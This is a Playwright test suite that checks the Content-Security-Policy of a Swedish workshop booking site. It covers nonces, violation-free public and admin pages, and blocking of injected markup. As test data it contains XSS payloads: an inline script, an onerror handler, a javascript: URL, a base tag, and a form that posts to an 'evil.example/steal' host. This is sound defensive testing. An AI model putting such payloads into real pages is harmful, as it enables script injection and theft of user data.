import { expect, test, type Page } from '@playwright/test';
import { ADMIN_EMAIL, ADMIN_PASSWORD } from './credentials';
import { createStartedOrder } from './orders';

/**
 * H3.1 — the page Content-Security-Policy, proven in a browser.
 *
 * Run this against a **production build**, not `pnpm dev`: the development
 * policy is deliberately looser (`'unsafe-eval'`, inline styles), so a pass
 * there says nothing about what customers get. Start the built server behind
 * the same-origin proxy and point the suite at it with `E2E_PORT`.
 *
 * A violation is whatever the browser itself reports through the
 * `securitypolicyviolation` event — not a string match on console output — so
 * a blocked script, style element, font, image, frame or request all count.
 */

interface Violation {
  readonly directive: string;
  readonly blocked: string;
  readonly source: string;
}

const VIOLATIONS_KEY = '__cspViolations';

async function recordViolations(page: Page): Promise<void> {
  await page.addInitScript((key: string) => {
    const store: Violation[] = [];
    Reflect.set(window, key, store);
    document.addEventListener('securitypolicyviolation', (event) => {
      store.push({
        directive: event.violatedDirective,
        blocked: event.blockedURI,
        source: `${event.sourceFile}:${String(event.lineNumber)}`,
      });
    });
  }, VIOLATIONS_KEY);
}

async function violations(page: Page): Promise<unknown> {
  return page.evaluate(
    (key: string) => Reflect.get(window, key) as unknown,
    VIOLATIONS_KEY,
  );
}

/**
 * Adds `markup` to every HTML document the server returns, before `</body>`.
 * The realistic attack is HTML that reaches the document unescaped; a script
 * created from the test through the automation protocol would inherit trust
 * under `strict-dynamic` and prove nothing.
 */
async function injectIntoDocuments(page: Page, markup: string): Promise<void> {
  await page.route('**/*', async (route) => {
    if (route.request().resourceType() !== 'document') {
      await route.continue();
      return;
    }
    const response = await route.fetch();
    const html = (await response.text()).replace('</body>', `${markup}</body>`);
    await route.fulfill({ response, body: html });
  });
}

async function login(page: Page, returnTo: string): Promise<void> {
  await page.goto(`/admin/logga-in?returnTo=${encodeURIComponent(returnTo)}`);
  await page.getByLabel('E-post').fill(ADMIN_EMAIL);
  await page.getByLabel('Lösenord').fill(ADMIN_PASSWORD);
  await page.getByRole('button', { name: /logga in/i }).click();
  await expect(page).toHaveURL(
    (url) => !url.pathname.startsWith('/admin/logga-in'),
  );
}

const PUBLIC_ROUTES = [
  '/',
  '/tjanster',
  '/tjanster/bilservice',
  '/om-oss',
  '/kontakt',
  '/boka',
  '/integritetspolicy',
  '/finns-inte',
  '/tjanster/finns-inte',
] as const;

const ADMIN_ROUTES = [
  '/admin',
  '/admin/kunder',
  '/admin/fordon',
  '/admin/lager',
  '/admin/bokningar',
  '/admin/arbetsordrar',
  '/admin/installningar',
] as const;

test.describe('page Content-Security-Policy', () => {
  test('every document carries a policy with a fresh nonce', async ({
    request,
  }) => {
    const first = await request.get('/');
    const second = await request.get('/');

    const policy = first.headers()['content-security-policy'];
    expect(policy).toBeDefined();
    expect(policy).toContain("object-src 'none'");
    expect(policy).toContain("frame-ancestors 'none'");
    expect(policy).not.toMatch(/script-src[^;]*'unsafe-inline'/);

    const nonceOf = (value: string | undefined): string | undefined =>
      /'nonce-([^']+)'/.exec(value ?? '')?.[1];
    const firstNonce = nonceOf(policy);
    const secondNonce = nonceOf(second.headers()['content-security-policy']);
    expect(firstNonce).toBeDefined();
    expect(secondNonce).toBeDefined();
    expect(firstNonce).not.toBe(secondNonce);
  });

  test("Next's own scripts carry the nonce the header announces", async ({
    request,
  }) => {
    const response = await request.get('/');
    const nonce = /'nonce-([^']+)'/.exec(
      response.headers()['content-security-policy'] ?? '',
    )?.[1];
    expect(nonce).toBeDefined();

    const html = await response.text();
    const scriptTags = html.match(/<script\b[^>]*>/g) ?? [];
    const executable = scriptTags.filter(
      (tag) => !tag.includes('application/ld+json'),
    );
    expect(executable.length).toBeGreaterThan(0);
    for (const tag of executable) {
      expect(tag).toContain(`nonce="${nonce ?? ''}"`);
    }
  });

  test('markup an attacker injected into the page does not run', async ({
    page,
  }) => {
    // The realistic attack is HTML that reaches the document unescaped, so
    // the test rewrites the server's response rather than calling
    // `document.createElement` from the test: a script created by code the
    // browser already trusts (here, the automation protocol) inherits that
    // trust under `strict-dynamic` and proves nothing.
    await injectIntoDocuments(
      page,
      [
        '<script>window.__injectedScript = true;</script>',
        '<img src="x" onerror="window.__injectedHandler = true">',
      ].join(''),
    );

    await recordViolations(page);
    await page.goto('/');
    await page.waitForLoadState('networkidle');

    const ran = await page.evaluate(() => ({
      script: Reflect.get(window, '__injectedScript') === true,
      handler: Reflect.get(window, '__injectedHandler') === true,
    }));
    expect(ran).toEqual({ script: false, handler: false });

    // The browser reported the block itself, which is the proof the policy is
    // what stopped them rather than something else.
    expect(JSON.stringify(await violations(page))).toContain('script-src');
  });

  for (const route of PUBLIC_ROUTES) {
    test(`public ${route} raises no violation`, async ({ page }) => {
      await recordViolations(page);
      await page.goto(route);
      await page.waitForLoadState('networkidle');
      expect(await violations(page)).toEqual([]);
    });
  }

  test('the booking overlay opens without a violation', async ({ page }) => {
    await recordViolations(page);
    await page.goto('/');
    await page
      .locator('button[aria-haspopup="dialog"]:visible')
      .first()
      .click();
    await expect(page.getByRole('dialog')).toBeVisible();
    expect(await violations(page)).toEqual([]);
  });

  test('the login page raises no violation', async ({ page }) => {
    await recordViolations(page);
    await page.goto('/admin/logga-in');
    await page.waitForLoadState('networkidle');
    expect(await violations(page)).toEqual([]);
  });

  test('signed-in admin pages raise no violation', async ({ page }) => {
    await recordViolations(page);
    await login(page, '/admin');

    for (const route of ADMIN_ROUTES) {
      await page.goto(route);
      await page.waitForLoadState('networkidle');
      expect(await violations(page), route).toEqual([]);
    }
  });

  test('planning, its sheets and their pickers raise no violation', async ({
    page,
  }) => {
    await recordViolations(page);
    await login(page, '/admin');
    await page.goto('/admin/bokningar?vy=vecka');
    await page.getByRole('combobox', { name: 'Filtrera på mekaniker' }).click();
    await page.keyboard.press('Escape');
    await page.getByRole('button', { name: 'Ny bokning' }).click();
    const sheet = page.getByRole('dialog', { name: 'Ny bokning' });
    await sheet.getByRole('combobox', { name: 'Längd' }).click();
    await page.getByRole('option', { name: '2 tim', exact: true }).click();
    await sheet.getByRole('button', { name: 'Datum' }).click();
    await page.keyboard.press('Escape');
    // The question about losing it is a layer of its own.
    await sheet.getByRole('button', { name: 'Avbryt' }).click();
    await page.getByRole('button', { name: 'Kasta ändringarna' }).click();
    await expect(page.getByRole('dialog')).toHaveCount(0);
    expect(await violations(page)).toEqual([]);
  });

  test('the company details pickers raise no violation', async ({ page }) => {
    await recordViolations(page);
    await login(page, '/admin/installningar');
    const form = page.getByRole('region', { name: 'Företagsuppgifter' });
    await form.getByRole('button', { name: 'Lägg till specialdag' }).click();
    const day = form.getByRole('group', { name: 'Specialdag 1' });
    await day.getByRole('button', { name: 'Datum' }).click();
    await page.keyboard.press('Escape');
    await day.getByRole('checkbox').setChecked(false);
    await day.getByRole('button', { name: /^Öppnar/ }).click();
    await page.keyboard.press('Escape');
    expect(await violations(page)).toEqual([]);
  });

  test('the order filters, an order, its menu and its tabs raise no violation', async ({
    page,
  }) => {
    await recordViolations(page);
    await login(page, '/admin/arbetsordrar?status=ALL');
    await page.getByRole('button', { name: /^Filter/ }).click();
    const filters = page.getByRole('dialog');
    await filters.getByRole('combobox', { name: 'Filtrera på status' }).click();
    await page.keyboard.press('Escape');
    await filters.getByRole('button', { name: 'Visa arbetsordrar' }).click();
    expect(await violations(page)).toEqual([]);

    const { workOrder } = await createStartedOrder(page, 'policyn');
    await page.goto(`/admin/arbetsordrar/${workOrder.id}`);
    await page.getByRole('combobox', { name: 'Mekaniker' }).click();
    await page.keyboard.press('Escape');
    await page.getByRole('button', { name: 'Fler åtgärder' }).click();
    await page.getByRole('button', { name: 'Avbryt arbetsorder' }).click();
    const question = page.getByRole('dialog', { name: 'Avbryt arbetsorder' });
    await expect(question).toBeVisible();
    await page.keyboard.press('Escape');
    await expect(question).toHaveCount(0);
    for (const name of ['Dokument', 'Historik']) {
      await page.getByRole('tab', { name }).click();
      await expect(page.getByRole('tabpanel', { name })).toBeVisible();
    }
    expect(await violations(page)).toEqual([]);
  });

  test('customer and vehicle pages, their menus and dialogs raise no violation', async ({
    page,
  }) => {
    await recordViolations(page);
    await login(page, '/admin');
    const { customer, vehicle } = await createStartedOrder(page, 'policyn');

    await page.goto(`/admin/kunder/${customer.id}`);
    await page.getByRole('combobox', { name: 'Typ' }).click();
    await page.keyboard.press('Escape');
    await expect(page.getByRole('option')).toHaveCount(0);
    await page.getByRole('button', { name: 'Fler åtgärder' }).click();
    await page.getByRole('button', { name: 'Inaktivera kund' }).click();
    await expect(
      page.getByRole('dialog', { name: 'Inaktivera kund' }),
    ).toBeVisible();
    await page.keyboard.press('Escape');
    expect(await violations(page)).toEqual([]);

    await page.goto(`/admin/fordon/${vehicle.id}`);
    await page.getByLabel('Första registrering').click();
    await page.keyboard.press('Escape');
    // A layer that is closing takes focus back, and that closes the next one.
    await expect(page.getByRole('gridcell')).toHaveCount(0);
    await page.getByRole('button', { name: 'Fler åtgärder' }).click();
    await page.getByRole('button', { name: 'Byt ägare' }).click();
    await expect(page.getByRole('dialog', { name: 'Byt ägare' })).toBeVisible();
    await page.keyboard.press('Escape');
    await expect(page.getByRole('dialog')).toHaveCount(0);
    await page.getByRole('button', { name: 'Ny avläsning' }).click();
    await page.keyboard.press('Escape');
    await expect(page.getByRole('dialog')).toHaveCount(0);
    expect(await violations(page)).toEqual([]);

    await page.getByRole('link', { name: 'Ny arbetsorder' }).click();
    const sheet = page.getByRole('dialog', { name: 'Ny arbetsorder' });
    await sheet.getByRole('combobox').first().click();
    await page.keyboard.press('Escape');
    expect(await violations(page)).toEqual([]);
  });

  test('a prefetch header does not get a document past the policy', async ({
    request,
  }) => {
    // Header-based exclusions are chosen by the client. Before the review
    // that added this test, `Purpose: prefetch` returned a full HTML document
    // with no policy, and `next-router-prefetch` let the client pick the
    // nonce Next stamped onto its scripts.
    for (const [key, value] of [
      ['purpose', 'prefetch'],
      ['sec-purpose', 'prefetch'],
      ['next-router-prefetch', '1'],
    ] as const) {
      const response = await request.get('/', {
        headers: { [key]: value, 'x-nonce': 'ATTACKER' },
      });
      expect(response.headers()['content-security-policy'], key).toContain(
        "'nonce-",
      );
      expect(await response.text(), key).not.toContain('ATTACKER');
    }
  });

  test('an unknown service is a real 404 that still carries the policy', async ({
    request,
  }) => {
    const response = await request.get('/tjanster/finns-inte');
    expect(response.status()).toBe(404);
    expect(response.headers()['content-security-policy']).toContain("'nonce-");
  });
});

test.describe('injected markup the policy refuses', () => {
  test('a javascript: URL does not run', async ({ page }) => {
    await injectIntoDocuments(
      page,
      '<a id="injected-js" href="javascript:window.__injectedUrl=true" style="position:fixed;top:0;left:0;z-index:99999;display:block;width:50px;height:50px">x</a>',
    );
    await recordViolations(page);
    await page.goto('/');
    await page.locator('#injected-js').click();
    await expect
      .poll(async () => JSON.stringify(await violations(page)))
      .toContain('script-src');
    expect(
      await page.evaluate(() => Reflect.get(window, '__injectedUrl') === true),
    ).toBe(false);
  });

  test('a <base> element cannot redirect relative URLs', async ({ page }) => {
    await injectIntoDocuments(page, '<base href="https://evil.example/">');
    await recordViolations(page);
    await page.goto('/');
    expect(await page.evaluate(() => document.baseURI)).not.toContain(
      'evil.example',
    );
    expect(JSON.stringify(await violations(page))).toContain('base-uri');
  });

  test('external frames, objects, stylesheets and style elements are refused', async ({
    page,
  }) => {
    await injectIntoDocuments(
      page,
      [
        '<iframe src="https://example.com/"></iframe>',
        '<object data="https://example.com/x.swf"></object>',
        '<link rel="stylesheet" href="https://example.com/x.css">',
        '<style>body{outline:7px solid rgb(1, 2, 3)}</style>',
      ].join(''),
    );
    await recordViolations(page);
    const response = await page.goto('/');
    await page.waitForLoadState('networkidle');
    const reported = JSON.stringify(await violations(page));
    expect(reported).toContain('frame-src');
    expect(reported).toContain('object-src');
    expect(reported).toContain('style-src');

    // The development policy allows inline style elements on purpose (the
    // dev CSS pipeline injects them); only a production policy refuses one.
    const policy = response?.headers()['content-security-policy'] ?? '';
    if (!/style-src[^;]*'unsafe-inline'/.test(policy)) {
      expect(
        await page.evaluate(() => getComputedStyle(document.body).outlineColor),
      ).not.toBe('rgb(1, 2, 3)');
    }
  });

  test('a form cannot post off-site', async ({ page }) => {
    await injectIntoDocuments(
      page,
      '<form id="injected-form" action="https://evil.example/steal" method="post"><input name="a" value="b"></form>',
    );
    await recordViolations(page);
    await page.goto('/');
    await page.evaluate(() => {
      const form = document.getElementById('injected-form');
      if (form instanceof HTMLFormElement) {
        form.submit();
      }
    });
    await expect
      .poll(async () => JSON.stringify(await violations(page)))
      .toContain('form-action');
    expect(new URL(page.url()).host).not.toBe('evil.example');
  });

  test('a data: image is still allowed', async ({ page }) => {
    await page.goto('/');
    const loaded = await page.evaluate(
      () =>
        new Promise<boolean>((resolve) => {
          const image = new Image();
          image.onload = () => {
            resolve(true);
          };
          image.onerror = () => {
            resolve(false);
          };
          image.src =
            'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=';
        }),
    );
    expect(loaded).toBe(true);
  });
});

test.describe('client-side navigation under the policy', () => {
  // `page.goto` loads a fresh document every time. These follow links, so
  // every page after the first arrives as an RSC payload into the document
  // (and the nonce) the first one set up.
  test('the public menu, back and forward raise no violation', async ({
    page,
  }) => {
    await page.setViewportSize({ width: 1400, height: 900 });
    await recordViolations(page);
    await page.goto('/');
    const menu = page.getByRole('navigation', { name: 'Huvudmeny' });
    const hrefs = await menu
      .getByRole('link')
      .evaluateAll((links) => links.map((link) => link.getAttribute('href')));
    expect(hrefs.length).toBeGreaterThan(2);
    for (const href of hrefs) {
      if (href === null) {
        continue;
      }
      await menu.locator(`a[href="${href}"]`).click();
      await expect(page).toHaveURL((url) => url.pathname === href);
      await page.waitForLoadState('networkidle');
    }
    await page.goBack();
    await page.goBack();
    await page.goForward();
    await page.waitForLoadState('networkidle');
    expect(await violations(page)).toEqual([]);
  });

  test('the admin rail, a toast, a dialog and a sheet raise no violation', async ({
    page,
  }) => {
    await page.setViewportSize({ width: 1400, height: 900 });
    await recordViolations(page);
    await login(page, '/admin');
    const rail = page.getByRole('navigation', { name: 'Admin' }).first();
    const hrefs = await rail
      .getByRole('link')
      .evaluateAll((links) => links.map((link) => link.getAttribute('href')));
    for (const href of hrefs) {
      if (href === null) {
        continue;
      }
      await rail.locator(`a[href="${href}"]`).first().click();
      await expect(page).toHaveURL((url) => url.pathname === href);
      await page.waitForLoadState('networkidle');
    }

    await page.goto('/admin/styleguide');
    await page.getByRole('button', { name: 'Fel (stannar kvar)' }).click();
    await expect(
      page.getByText('Arbetsordern har ändrats av någon annan.'),
    ).toBeVisible();
    // Sonner's stylesheet is allowed by hash; if the hash went stale the toast
    // would render unstyled, in the document flow instead of fixed.
    expect(
      await page
        .locator('[data-sonner-toaster]')
        .first()
        .evaluate((toaster) => getComputedStyle(toaster).position),
    ).toBe('fixed');

    await page
      .getByRole('button', { name: 'Ta bort arbetsorder', exact: true })
      .first()
      .click();
    await expect(page.getByRole('dialog')).toBeVisible();
    await page.keyboard.press('Escape');
    await page.getByRole('button', { name: 'Öppna panel' }).click();
    await expect(page.getByRole('dialog')).toBeVisible();
    await page.keyboard.press('Escape');

    // Radix `Select.Viewport` renders its own `<style>`, which needs the
    // nonce passed in (lib/security/nonce.ts). Opening one is what checks it:
    // a closed select renders nothing.
    await page.locator('#sg-select').click();
    await expect(page.getByRole('listbox')).toBeVisible();
    await page.keyboard.press('Escape');
    expect(await violations(page)).toEqual([]);
  });
});
